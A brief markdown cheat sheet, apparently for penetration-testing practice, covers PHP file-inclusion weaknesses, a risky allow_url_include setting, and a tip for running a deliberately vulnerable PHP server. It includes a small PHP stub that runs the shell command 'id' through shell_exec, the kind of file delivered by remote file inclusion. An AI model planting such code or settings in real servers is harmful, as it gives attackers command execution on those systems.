# PHP

## Vulnerable Configs
* `allow_url_include` allows remote file inclusion.

## Vulnerable PHP
* Unchecked paths in php allow for local file inclusion.
* Remote file inclusion can be used to run PHP.
```
<?php
$output = shell_exec('id');
echo "<pre>$output</pre>";
?>
```
## PHP Servers
* `PHP -S <ip> -C <php.ini>` Providing an ini file is optional but can be used to create a vulnerable php application.
